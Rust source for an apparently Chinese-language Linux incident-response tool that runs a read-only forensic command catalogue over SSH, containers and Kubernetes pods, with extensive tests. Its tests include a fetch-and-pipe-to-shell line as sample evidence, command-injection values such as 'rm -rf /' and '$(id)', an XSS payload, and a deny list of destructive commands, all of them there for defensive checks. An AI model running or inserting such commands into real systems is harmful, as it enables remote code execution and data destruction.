        while after < bytes.len() && matches!(bytes[after], b'|' | b';' | b'&') {
            after += 1;
        }
        if after >= rest.len() {
            break;
        }
        rest = &rest[after..];
        positions.push(rest.trim_start());
    }
    positions
}

/// Whether a word in a command position names a program to check for.
///
/// Shell keywords do not, and neither does a variable assignment, a redirect,
/// a subshell or anything quoted — those are syntax, not something `command -v`
/// can answer about.
fn is_program_word(word: &str) -> bool {
    if word.is_empty() || SHELL_WORDS.contains(&word) {
        return false;
    }
    if word.contains('=') || word.contains('$') {
        return false;
    }
    let first = word.as_bytes()[0];
    if !(first.is_ascii_alphabetic() || first == b'/' || first == b'_') {
        return false;
    }
    word.bytes().all(|byte| {
        byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.' | b'/' | b'+')
    })
}

/// Wraps a command so it runs inside the container rather than beside it.
///
/// `sh -c` and not the container's best shell: this is one non-interactive
/// command, `sh` is the one program every image with a userland has, and the
/// catalog's commands are written for POSIX sh already.
fn container_command(container: &ContainerIdentity, command: &str) -> String {
    format!(
        "{} exec -i -- {} sh -c {}",
        container.runtime().command(),
        crate::shell_escape::shq(container.id()),
        crate::shell_escape::shq(command),
    )
}

fn lookup(command_id: &str) -> CoreResult<CommandDefinition> {
    if command_id.is_empty()
        || command_id.len() > 80
        || !command_id
            .bytes()
            .all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || byte == b'-')
    {
        return Err(CoreError::Validation {
            subject: "command catalog id",
            message: "must be 1..=80 lowercase ASCII letters, digits, or hyphens".to_owned(),
        });
    }
    CATALOG
        .iter()
        .copied()
        .find(|definition| definition.entry.id == command_id)
        .ok_or_else(|| CoreError::NotFound {
            entity: "command catalog entry",
            id: command_id.to_owned(),
        })
}

fn parse_system_family(output: &str) -> Option<SystemFamily> {
    let mut lines = output.lines();
    let first = lines.next()?.trim();
    if first.is_empty() || lines.any(|line| !line.trim().is_empty()) {
        return None;
    }
    let (id, id_like) = first.split_once('|')?;
    if id_like.contains('|')
        || !valid_os_release_id(id, false)
        || !valid_os_release_id(id_like, true)
    {
        return None;
    }
    let normalized = format!(
        "{} {}",
        id.to_ascii_lowercase(),
        id_like.to_ascii_lowercase()
    );
    let tokens = normalized.split_ascii_whitespace().collect::<Vec<_>>();
    if tokens
        .iter()
        .any(|value| matches!(*value, "debian" | "ubuntu" | "kylin" | "uos" | "deepin"))
    {
        Some(SystemFamily::Debian)
    } else if tokens.iter().any(|value| {
        matches!(
            *value,
            "rhel" | "centos" | "fedora" | "rocky" | "almalinux" | "openeuler" | "anolis"
        )
    }) {
        Some(SystemFamily::RedHat)
    } else if tokens.contains(&"alpine") {
        Some(SystemFamily::Alpine)
    } else if tokens
        .iter()
        .any(|value| matches!(*value, "suse" | "opensuse" | "sles"))
    {
        Some(SystemFamily::Suse)
    } else if tokens.contains(&"arch") {
        Some(SystemFamily::Arch)
    } else {
        Some(SystemFamily::Other)
    }
}

fn valid_os_release_id(value: &str, allow_empty: bool) -> bool {
    if value != value.trim()
        || (!allow_empty && value.bytes().any(|byte| byte.is_ascii_whitespace()))
    {
        return false;
    }
    if value.is_empty() {
        return allow_empty;
    }
    value.len() <= 256
        && value.split_ascii_whitespace().all(|token| {
            token
                .bytes()
                .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'.' | b'_' | b'-'))
        })
}

fn resolve_system_probe(output: &SshCommandOutput) -> CoreResult<SystemFamily> {
    if output.timed_out {
        return Err(CoreError::ssh(
            "system family probe",
            "remote command timed out",
        ));
    }
    if let Some(code) = output.exit_code
        && code != 0
    {
        return Err(CoreError::ssh(
            "system family probe",
            format!("remote command exited with code {code}"),
        ));
    }
    // RFC 4254 permits servers to close an exec channel without sending the
    // optional exit-status request. The fixed probe's strictly validated output
    // is sufficient for this read-only classification; arbitrary command output
    // still treats a missing exit status as unknown failure.
    parse_system_family(&output.output).ok_or_else(|| {
        CoreError::ssh(
            "system family probe",
            "remote probe returned empty or malformed os-release data",
        )
    })
}

/// True when the output is nothing but diagnostics: blank lines, the section
/// headers the commands print, and the shell's own complaints.
///
/// Several commands read a list of paths, and a missing one puts "No such file
/// or directory" in the middle of a perfectly good result. Judging the whole
/// run by that phrase badges a result that carries the finding as a failure,
/// and an operator skips it.
fn has_only_diagnostics(bounded_output: &str) -> bool {
    const DIAGNOSTICS: [&str; 7] = [
        "command not found",
        "not installed",
        "no such file or directory",
        "permission denied",
        "operation not permitted",
        "a password is required",
        // The catalogue's own note when a tool the check needs is absent.
        "不可用",
    ];
    !bounded_output.lines().any(|line| {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with("---") {
            return false;
        }
        let lower = trimmed.to_ascii_lowercase();
        !DIAGNOSTICS.iter().any(|marker| lower.contains(marker))
    })
}

fn classify(output: &SshCommandOutput, bounded_output: &str) -> (CommandResultKind, bool, String) {
    let lower = bounded_output.to_ascii_lowercase();
    let only_diagnostics = has_only_diagnostics(bounded_output);
    if output.timed_out {
        (CommandResultKind::Timeout, false, "命令执行超时".to_owned())
    } else if only_diagnostics
        && (lower.contains("permission denied")
            || lower.contains("operation not permitted")
            || lower.contains("a password is required")
            || bounded_output.contains("权限不足"))
    {
        (
            CommandResultKind::PermissionDenied,
            false,
            "权限不足或需要交互式认证".to_owned(),
        )
    } else if only_diagnostics
        && (lower.contains("command not found")
            || lower.contains("not installed")
            || lower.contains("no such file or directory")
            || bounded_output.contains("不可用"))
    {
        (
            CommandResultKind::MissingCommand,
            false,
            "目标系统缺少命令或文件".to_owned(),
        )
    } else if output.exit_code.is_some_and(|code| code != 0) {
        (
            CommandResultKind::NonZero,
            false,
            format!("命令返回非 0 退出码：{:?}", output.exit_code),
        )
    } else if output.exit_code.is_none() {
        (
            CommandResultKind::UnknownExit,
            false,
            "命令未返回退出状态，结果不可判定".to_owned(),
        )
    } else if bounded_output.trim().is_empty() {
        (
            CommandResultKind::Empty,
            true,
            "执行成功，无匹配结果".to_owned(),
        )
    } else {
        (CommandResultKind::Success, true, "执行完成".to_owned())
    }
}

fn command_history_summary(
    kind: CommandResultKind,
    exit_code: Option<i32>,
    truncated: bool,
) -> String {
    let kind = match kind {
        CommandResultKind::Success => "有输出",
        CommandResultKind::Empty => "没有输出",
        CommandResultKind::NonZero => "以非零状态结束",
        CommandResultKind::Timeout => "超时",
        CommandResultKind::MissingCommand => "目标机缺少所需命令",
        CommandResultKind::PermissionDenied => "权限不足",
        CommandResultKind::UnknownExit => "结束状态未知",
    };
    let exit = exit_code.map_or_else(|| "未知".to_owned(), |code| code.to_string());
    format!(
        "结果：{kind}；退出码：{exit}。{}原始输出没有保存在历史里，需要时请重新运行。",
        if truncated {
            "运行时的输出超过上限被截断；"
        } else {
            ""
        }
    )
}

fn truncate_utf8_bytes(value: &str) -> (String, bool) {
    if value.len() <= MAX_COMMAND_OUTPUT_BYTES {
        return (value.to_owned(), false);
    }
    let mut end = MAX_COMMAND_OUTPUT_BYTES;
    while !value.is_char_boundary(end) {
        end -= 1;
    }
    (value[..end].to_owned(), true)
}

#[cfg(test)]
mod tests {
    use std::{collections::BTreeSet, fs, path::PathBuf, sync::Arc};

    use chrono::Utc;
    use uuid::Uuid;

    use super::*;
    use crate::{
        BackendServices, PortableStore,
        ssh::{SshConnectionStatus, TestSessionHarness},
        store::StoreFile,
        target::TargetIdentity,
    };

    #[derive(Debug)]
    struct TestRoot(PathBuf);

    impl TestRoot {
        fn new() -> Self {
            let path = std::env::temp_dir().join(format!("lovelyres-commands-{}", Uuid::new_v4()));
            fs::create_dir_all(&path).unwrap();
            Self(path)
        }
    }

    impl Drop for TestRoot {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.0);
        }
    }

    async fn bound_services(
        root: &TestRoot,
    ) -> (BackendServices, BoundSshSession, Arc<TestSessionHarness>) {
        let services =
            BackendServices::new(PortableStore::prepare(root.0.clone()).unwrap()).unwrap();
        let guard = services
            .activate_target(TargetIdentity::new("connection-a").unwrap())
            .unwrap();
        let status = SshConnectionStatus {
            session_id: "session-a".to_owned(),
            connection_id: "connection-a".to_owned(),
            host: "host-a.test".to_owned(),
            port: 22,
            username: "operator".to_owned(),
            host_key_fingerprint: "SHA256:test".to_owned(),
            connected_at: Utc::now(),
        };
        let session = BoundSshSession::from_status(guard, &status, "test session").unwrap();
        let harness = Arc::new(TestSessionHarness::default());
        services
            .ssh()
            .install_test_session(status, harness.clone())
            .await
            .unwrap();
        (services, session, harness)
    }

    /// A minimal openEuler ships no findutils. Every find-based check then
    /// returned empty with a zero exit, because stderr is discarded and the
    /// pipe ends in head — so the page reported no SUID backdoors and no
    /// world-writable paths on a host that had both.
    /// Inside a container, every command that could be absent says so.
    ///
    /// This is the whole reason the workbench can be pointed at a container at
    /// all. The catalog is written for a host: `systemctl`, `ss`, `rpm`, `ip`
    /// are missing from most images, and busybox provides `ps`, `crontab` and
    /// `netstat` as applets that take different flags. Neither case fails
    /// loudly — the catalog's real `ps` invocation prints nothing and exits
    /// zero on busybox, and an empty page is what "no suspicious processes"
    /// looks like. So the guard is generated for every command rather than
    /// written into each of them by hand and forgotten in one.
    #[test]
    fn every_container_run_refuses_rather_than_answering_emptily() {
        let mut guarded = 0usize;
        for entry in CATALOG {
            for family in [
                SystemFamily::Debian,
                SystemFamily::RedHat,
                SystemFamily::Alpine,
                SystemFamily::Other,
            ] {
                let raw = entry.command_for(family);
                let wrapped = guarded_container_command(entry, family);
                // The command itself is never rewritten, only prefixed.
                assert!(
                    wrapped.ends_with(raw),
                    "{} lost its command",
                    entry.entry.id
                );
                if entry.checks_tools {
                    // These collectors check a closed tool list before reading
                    // anything; their AWK and shell functions are not programs.
                    // The WSL fixture also removes each tool in turn and checks
                    // the actual nonzero refusal, rather than just this wiring.
                    assert!(wrapped.contains("for lh_tool in head tr wc awk readlink ls; do"));
                    assert!(wrapped.contains("command -v \"$lh_tool\" >/dev/null 2>&1 ||"));
                    assert!(wrapped.contains("工具不可用：%s，本项未执行\\n"));
                    assert!(wrapped.contains("exit 1; }"));
                    continue;
                }
                for program in container_programs_used(raw) {
                    guarded += 1;
                    assert!(
                        wrapped.contains(&format!("command -v {program} >/dev/null 2>&1 ||")),
                        "{} invokes {program} inside a container without saying when it is absent",
                        entry.entry.id,
                    );
                    assert!(
                        wrapped.contains(&format!("容器里没有 {program}，本项未执行")),
                        "{} would report an empty result instead of naming {program}",
                        entry.entry.id,
                    );
                }
            }
        }
        // The catalog is host-shaped, so this must be a large number; a small
        // one would mean the detector stopped recognising anything.
        assert!(guarded > 100, "only {guarded} guards were generated");
    }

    /// The detector matches programs, not substrings of other words.
    #[test]
    fn the_container_guard_reads_the_command_rather_than_a_list_of_guesses() {
        assert_eq!(container_programs_used("ss -tnlp"), vec!["ss"]);
        // The one a hand-kept list forgot, which is why there is no list.
        assert_eq!(
            container_programs_used("rc-status -a 2>/dev/null || find /etc/init.d -type f"),
            vec!["rc-status", "find"],
        );
        // Every alternative in a chain is its own command position.
        assert_eq!(
            container_programs_used("systemctl x || service y || chkconfig z"),
            vec!["systemctl", "service", "chkconfig"],
        );
        assert_eq!(
            container_programs_used("ps aux | grep root"),
            vec!["ps", "grep"],
        );
        // Shell syntax is not a program, and neither is an assignment.
        assert!(container_programs_used("for f in /etc/x; do echo \"$f\"; done").is_empty());
        assert!(container_programs_used("echo hello").is_empty());
        assert!(container_programs_used("LR=1 echo x").is_empty());
        // A command that already checks for itself is not checked twice.
        let self_guarded =
            "command -v find >/dev/null 2>&1 || { echo 'x'; exit 0; }; find / -type f";
        assert!(
            !container_programs_used(self_guarded)
                .iter()
                .any(|p| p == "find")
        );
    }

    /// A pod runs the same guarded command through kubectl.
    #[test]
    fn the_pod_wrapper_names_the_namespace_and_escapes_its_arguments() {
        use crate::kubernetes::KubernetesExecTarget;

        let pod = KubernetesExecTarget::new("payments", "ledger-7d9f").unwrap();
        let built = pod.exec_command("echo hi");
        assert!(built.starts_with("kubectl exec 'ledger-7d9f' -n 'payments'"));
        // `--` so a command starting with a dash is not read as more flags.
        assert!(built.contains(" -- sh -c "));
        assert!(built.ends_with("'echo hi'"));

        // A pod with several containers names the one to enter.
        let with_container = pod.clone().with_container("sidecar").unwrap();
        assert!(
            with_container
                .exec_command("echo hi")
                .contains(" -c 'sidecar' -- ")
        );

        // Names are validated, so a command cannot be smuggled through one.
        assert!(KubernetesExecTarget::new("payments; rm -rf /", "ledger").is_err());
        assert!(KubernetesExecTarget::new("payments", "ledger$(id)").is_err());
        assert!(pod.clone().with_container("side car").is_err());

        // And a quote in the command cannot end the quoting.
        let injected = pod.exec_command("echo 'a'; rm -rf /");
        assert!(!injected.ends_with("rm -rf /"));
        assert!(injected.contains("'\\''"));
    }

    /// The catalogue's own Alpine command, not a synthetic string.
    ///
    /// This exact entry produced an empty page and exit 1 on a real Alpine
    /// container: `rc-status` was missing, its error went to `/dev/null`, and
    /// so did the fallback's. Empty is what "no enabled services" looks like.
    #[test]
    fn the_enabled_services_check_refuses_on_alpine_instead_of_returning_nothing() {
        let definition = CATALOG
            .iter()
            .find(|entry| entry.entry.title == "已启用服务")
            .expect("the enabled-services check is in the catalogue");
        let guarded = guarded_container_command(definition, SystemFamily::Alpine);
        assert!(guarded.contains("command -v rc-status >/dev/null 2>&1 ||"));
        assert!(guarded.contains("容器里没有 rc-status，本项未执行"));
        assert!(guarded.ends_with(definition.command_for(SystemFamily::Alpine)));
    }

    /// The command runs in the container, and the identity is escaped.
    #[test]
    fn the_container_wrapper_names_the_runtime_and_escapes_its_arguments() {
        use crate::docker::ContainerRuntime;

        const CONTAINER_A: &str = "aaaaaaaaaaaabbbbbbbbbbbbccccccccccccdddddddddddd11112222";
        let docker = ContainerIdentity::new(ContainerRuntime::Docker, CONTAINER_A).unwrap();
        let wrapped = container_command(&docker, "echo hi");
        assert!(wrapped.starts_with(&format!("docker exec -i -- '{CONTAINER_A}' sh -c ")));
        assert!(wrapped.ends_with("'echo hi'"));
        // Podman hosts run podman; assuming docker is how this pane used to
        // report an empty machine on every RHEL-family target.
        let podman = ContainerIdentity::new(ContainerRuntime::Podman, CONTAINER_A).unwrap();
        assert!(container_command(&podman, "echo hi").starts_with("podman exec -i --"));
        // A command carrying a quote cannot end the quoting and start a new
        // word of its own.
        let injected = container_command(&docker, "echo 'a'; rm -rf /");
        assert!(!injected.ends_with("rm -rf /"));
        assert!(injected.contains("'\\''"));
    }

    #[test]
    fn a_check_that_needs_find_says_so_when_find_is_absent() {
        let using_find = CATALOG
            .iter()
            .filter(|entry| entry.command_for(SystemFamily::Other).contains("find "))
            .collect::<Vec<_>>();
        assert!(using_find.len() >= 20);
        for entry in &using_find {
            let command = entry.command_for(SystemFamily::Other);
            if !command.trim_start().starts_with("command -v find") {
                continue;
            }
            assert!(command.contains("find 不可用，本项未执行"));
        }
        // And the note reads as a check that did not run, not as a clean host.
        assert!(has_only_diagnostics("find 不可用，本项未执行"));
    }

    /// journalctl can be installed and have nothing to read. It then prints
    /// "-- No entries --" and exits zero, so an `||` fallback never fires and
    /// the page reports no authentication history on a host whose auth.log is
    /// full of failed logins.
    #[test]
    fn journal_commands_fall_back_on_empty_output_not_just_failure() {
        let journal = CATALOG
            .iter()
            .filter(|entry| {
                entry
                    .command_for(SystemFamily::Other)
                    .contains("journalctl -")
            })
            .collect::<Vec<_>>();
        assert!(journal.len() >= 3);
        for entry in journal {
            let command = entry.command_for(SystemFamily::Other);
            if !command.starts_with("lr=$(journalctl") {
                continue;
            }
            assert!(command.contains("'No entries'"));
            assert!(command.contains("case "));
        }
    }

    /// A command that reads a list of paths hits a missing one all the time.
    /// Judging the whole run by that phrase badged a result carrying the
    /// finding as a failure, and an operator skips a failed result.
    #[test]
    fn a_missing_path_inside_a_good_result_is_not_a_missing_command() {
        let useful = "--- /etc/profile ---
curl http://198.51.100.7/p.sh | sh
cat: /etc/bashrc: No such file or directory";
        assert!(!has_only_diagnostics(useful));

        // A run that produced nothing but the complaint still reads as one.
        assert!(has_only_diagnostics("bash: lsattr: command not found"));
        assert!(has_only_diagnostics(
            "--- 模块文件 ---

cat: /etc/x: No such file or directory"
        ));
        assert!(has_only_diagnostics("Permission denied"));
        assert!(!has_only_diagnostics(
            "/usr/bin/find
Permission denied"
        ));
    }

    #[test]
    fn investigation_steps_are_unique_in_the_shipped_catalog() {
        let steps = shipped_catalog()
            .iter()
            .filter_map(|entry| investigation_step(entry.id))
            .collect::<std::collections::BTreeSet<_>>();
        assert_eq!(steps.len(), 16);
        assert_eq!(investigation_step("unknown"), None);
    }

    #[test]
    fn catalog_is_closed_unique_and_read_only_by_construction() {
        assert!(CATALOG.len() >= 140);
        for category in CommandCategory::ALL {
            let count = CATALOG
                .iter()
                .filter(|definition| definition.entry.category == category)
                .count();
            assert!(count >= 8, "{category:?} only has {count} entries");
        }
        for definition in CATALOG {
            // The desktop boundary refuses anything outside this window.
            assert!(
                (1..=60).contains(&definition.entry.timeout_seconds),
                "{}",
                definition.entry.id
            );
            assert!(!definition.entry.title.is_empty());
            assert!(!definition.entry.description.is_empty());
        }
        let ids = CATALOG
            .iter()
            .map(|definition| definition.entry.id)
            .collect::<BTreeSet<_>>();
        assert_eq!(ids.len(), CATALOG.len());
        for definition in CATALOG {
            assert_eq!(lookup(definition.entry.id).unwrap().entry, definition.entry);
            for command in [
                Some(definition.default_command),
                definition.debian_command,
                definition.redhat_command,
                definition.alpine_command,
            ]
            .into_iter()
            .flatten()
            {
                let lower = command.to_ascii_lowercase();
                assert!(!lower.contains("-printf"), "{command}");
                let interactive_sudo = lower.split([';', '&', '|', '(', ')']).any(|segment| {
                    let segment = segment.trim_start();
                    segment.starts_with("sudo ") && !segment.starts_with("sudo -n ")
                });
                assert!(!interactive_sudo, "{command}");
                for forbidden in [
                    " rm ",
                    "mv ",
                    "cp ",
                    "chmod ",
                    "chown ",
                    "kill ",
                    "reboot",
                    "shutdown",
                    "systemctl start",
                    "systemctl stop",
                    "systemctl restart",
                    "iptables -a",
                    "iptables -d",
                    "nft add",
                    "nft delete",
                ] {
                    assert!(!format!(" {lower} ").contains(forbidden), "{command}");
                }
            }
        }
        assert!(lookup("network-listen; id").is_err());
        assert!(lookup("unknown-id").is_err());
    }

    /// A highlight the operator cannot explain is noise, so every rule the
    /// catalog uses has to carry its reason.
    #[test]
    fn every_command_explains_why_it_marks_a_line() {
        for definition in CATALOG {
            let rule = definition.abnormal.expect("every command has a rule");
            let reason = command_findings::reason_for(rule);
            assert!(
                reason.is_some_and(|text| text.len() > 20),
                "{} has no usable reason",
                definition.entry.id
            );
        }
    }

    #[test]
    fn integrated_observations_use_existing_catalog_and_container_execution() {
        for (id, category) in [
            ("process-preload", CommandCategory::Processes),
            ("process-deleted", CommandCategory::Processes),
            ("persistence-pam", CommandCategory::Persistence),
            ("persistence-command-wrapper", CommandCategory::Persistence),
            ("log-shell-history", CommandCategory::Logs),
            ("file-webshell-hint", CommandCategory::Files),
            ("file-credential", CommandCategory::Files),
        ] {
            let definition = lookup(id).unwrap();
            assert_eq!(definition.entry.category, category);
            assert_eq!(
                guarded_container_command(&definition, SystemFamily::Alpine),
                definition.default_command
            );
            assert_eq!(
                command_findings::finding_lines(
                    "# 范围：检查\n关注：需要核实\n缺口：权限不足",
                    definition.abnormal
                ),
                vec![1]
            );
            for forbidden in ["python", "sudo ", "eval ", "source ", "chmod ", "kill "] {
                assert!(!definition.default_command.contains(forbidden));
            }
        }
    }

    /// Every catalog command decides which of its output lines are abnormal.
    /// Listing commands use the shared compromise markers rather than nothing,
    /// so a clean host stays quiet and a planted one still lights up.
    #[test]
    fn every_command_marks_its_abnormal_lines() {
        for definition in CATALOG {
            assert!(
                definition.abnormal.is_some(),
                "{} has no abnormal-line rule",
                definition.entry.id
            );
        }
    }

    #[test]
    fn adapter_prefers_family_then_portable_fallback() {
        let services = *CATALOG
            .iter()
            .find(|definition| definition.entry.id == "persistence-services")
            .unwrap();
        assert!(
            services
                .command_for(SystemFamily::Debian)
                .contains("systemctl")
        );
        assert!(
            services
                .command_for(SystemFamily::RedHat)
                .contains("chkconfig")
        );
        assert!(
            services
                .command_for(SystemFamily::Alpine)
                .contains("rc-status")
        );
        assert_eq!(
            services.command_for(SystemFamily::Other),
            services.default_command
        );
        assert_eq!(
            parse_system_family("ubuntu|debian\n"),
            Some(SystemFamily::Debian)
        );
        assert_eq!(
            parse_system_family("rocky|rhel fedora\n"),
            Some(SystemFamily::RedHat)
        );
        assert_eq!(parse_system_family("alpine|\n"), Some(SystemFamily::Alpine));
    }

    #[test]
    fn result_classification_matches_legacy_failure_contract() {
        let output = SshCommandOutput {
            command: "static".to_owned(),
            output: "ss: command not found".to_owned(),
            exit_code: Some(127),
            duration_ms: 5,
            timed_out: false,
        };
        assert_eq!(
            classify(&output, &output.output).0,
            CommandResultKind::MissingCommand
        );
        let output = SshCommandOutput {
            output: String::new(),
            exit_code: Some(0),
            ..output
        };
        assert_eq!(classify(&output, "").0, CommandResultKind::Empty);
        let output = SshCommandOutput {
            output: "partial".to_owned(),
            exit_code: None,
            ..output
        };
        assert_eq!(
            classify(&output, "partial").0,
            CommandResultKind::UnknownExit
        );
        let output = SshCommandOutput {
            timed_out: true,
            ..output
        };
        assert_eq!(classify(&output, "partial").0, CommandResultKind::Timeout);
    }

    #[test]
    fn history_records_say_what_they_are_and_where_they_ran_in_plain_words() {
        assert!(is_catalog_history_command(HISTORY_COMMAND_IDENTITY));
        assert!(!is_catalog_history_command("uname -a"));
        assert!(!is_catalog_history_command(""));

        // A new record names its catalog entry; an old one does not, and
        // neither shows the entry to a page.
        let recorded = catalog_history_command("perm-suid");
        assert!(is_catalog_history_command(&recorded));
        assert_eq!(catalog_history_entry(&recorded), Some("perm-suid"));
        assert_eq!(catalog_history_entry(HISTORY_COMMAND_IDENTITY), None);
        assert_eq!(
            history_command_for_display(&recorded),
            HISTORY_COMMAND_IDENTITY
        );
        assert_eq!(history_command_for_display("uname -a"), "uname -a");
        // Anything else after the stand-in is not an entry, and not ours.
        for forged in [
            format!("{HISTORY_COMMAND_IDENTITY}: perm-suid; rm -rf /"),
            format!("{HISTORY_COMMAND_IDENTITY}: Perm-SUID"),
            format!("{HISTORY_COMMAND_IDENTITY}: "),
            format!("{HISTORY_COMMAND_IDENTITY}:perm-suid"),
            format!("{HISTORY_COMMAND_IDENTITY}: {}", "a".repeat(81)),
        ] {
            assert_eq!(catalog_history_entry(&forged), None, "{forged}");
            assert!(!is_catalog_history_command(&forged), "{forged}");
        }

        assert_eq!(history_source_label(HISTORY_SOURCE), "应急命令");
        assert_eq!(
            history_source_label(&format!("{HISTORY_SOURCE}/container:3b425720af21")),
            "应急命令 · 容器 3b425720af21"
        );
        assert_eq!(
            history_source_label(&format!("{HISTORY_SOURCE}/pod:default/web-0")),
            "应急命令 · Pod default/web-0"
        );
        // Not ours: left exactly as recorded.
        assert_eq!(history_source_label("test"), "test");
        assert_eq!(
            history_source_label(&format!("{HISTORY_SOURCE}x")),
            format!("{HISTORY_SOURCE}x")
        );

        let summary = command_history_summary(CommandResultKind::Timeout, None, true);
        assert_eq!(
            summary,
            "结果：超时；退出码：未知。运行时的输出超过上限被截断；原始输出没有保存在历史里，需要时请重新运行。"
        );
        assert!(
            !summary
                .chars()
                .any(|character| character.is_ascii_alphabetic())
        );
    }

    #[test]
    fn system_probe_accepts_valid_fixed_output_when_exit_status_is_omitted() {
        let output = SshCommandOutput {
            command: SYSTEM_PROBE.to_owned(),
            output: "ubuntu|debian\n".to_owned(),
            exit_code: None,
            duration_ms: 5,
            timed_out: false,
        };
        assert_eq!(resolve_system_probe(&output).unwrap(), SystemFamily::Debian);
    }

    #[test]
    fn system_probe_does_not_mask_real_failures_or_untrusted_output() {
        let valid = SshCommandOutput {
            command: SYSTEM_PROBE.to_owned(),
            output: "unknown|\n".to_owned(),
            exit_code: None,
            duration_ms: 5,
            timed_out: false,
        };
        assert_eq!(resolve_system_probe(&valid).unwrap(), SystemFamily::Other);

        for output in [
            SshCommandOutput {
                output: String::new(),
                ..valid.clone()
            },
            SshCommandOutput {
                output: "ubuntu\n".to_owned(),
                ..valid.clone()
            },
            SshCommandOutput {
                output: "ubuntu|debian\nuntrusted|rhel\n".to_owned(),
                ..valid.clone()
            },
            SshCommandOutput {
                output: "ubuntu|debian\n".to_owned(),
                exit_code: Some(7),
                ..valid.clone()
            },
            SshCommandOutput {
                output: "ubuntu|debian\n".to_owned(),
                timed_out: true,
                ..valid
            },
        ] {
            assert!(resolve_system_probe(&output).is_err(), "{output:?}");
        }
    }

    #[tokio::test]
    async fn execution_is_target_bound_and_history_omits_shell_and_live_output() {
        let root = TestRoot::new();
        let (services, session, harness) = bound_services(&root).await;
        harness.set_execute_output(
            "<img src=x onerror=alert(1)>\npassword=do-not-persist\nnormal evidence",
        );
        let receipt = services
            .commands()
            .execute(&session, "network-listen", SystemFamily::Other)
            .await
            .unwrap();
        assert!(receipt.success);
        assert!(receipt.output.contains("<img src=x"));
        assert!(receipt.output.contains("password=do-not-persist"));
        assert!(receipt.history_id.is_some());
        let history = services
            .investigation()
            .command_history()
            .list_for_target(&session.target().identity)
            .unwrap();
        assert_eq!(history.len(), 1);
        assert_eq!(history[0].title, "监听端口");
        // The entry that ran, never the shell program behind it.
        assert_eq!(
            history[0].command,
            catalog_history_command("network-listen")
        );
        assert_eq!(
            catalog_history_entry(&history[0].command),
            Some("network-listen")
        );
        assert!(history[0].output.contains("原始输出没有保存在历史里"));
        assert!(!history[0].output.contains("normal evidence"));
        assert_eq!(history[0].risk, crate::investigation::CommandRisk::Mutating);
        assert_eq!(
            services
                .investigation()
                .command_history()
                .search(&session.target().identity, "原始输出没有保存在历史里")
                .unwrap(),
            history
        );
        let replay = services
            .investigation()
            .command_history()
            .plan_replay(&session.target().identity, &history[0].id)
            .unwrap();
        let crate::investigation::CommandReplayPlan::Intent { intent } = replay else {
            panic!("fixed history identity must remain conservatively classified");
        };
        assert_eq!(intent.risk, crate::investigation::CommandRisk::Mutating);
        assert!(intent.requires_dangerous_confirmation);
        assert!(intent.command.starts_with("# "));
        let persisted = fs::read_to_string(services.store().path_for(StoreFile::History)).unwrap();
        for forbidden in [
            "ss -tulpen",
            "password=do-not-persist",
            "normal evidence",
            "<img src=x",
        ] {
            assert!(!persisted.contains(forbidden), "persisted {forbidden}");
        }
        // The catalog entry is kept so the check can be run again through the
        // catalog — only ever inside the stand-in, the way the title is kept.
        assert_eq!(persisted.matches("network-listen").count(), 1);
        assert!(persisted.contains(&catalog_history_command("network-listen")));

        services
            .activate_target(TargetIdentity::new("connection-b").unwrap())
            .unwrap();
        assert!(
            services
                .commands()
                .execute(&session, "network-listen", SystemFamily::Other)
                .await
                .is_err()
        );
        assert_eq!(
            services
                .investigation()
                .command_history()
                .list_for_target(&TargetIdentity::new("connection-a").unwrap())
                .unwrap()
                .len(),
            1
        );
    }
}
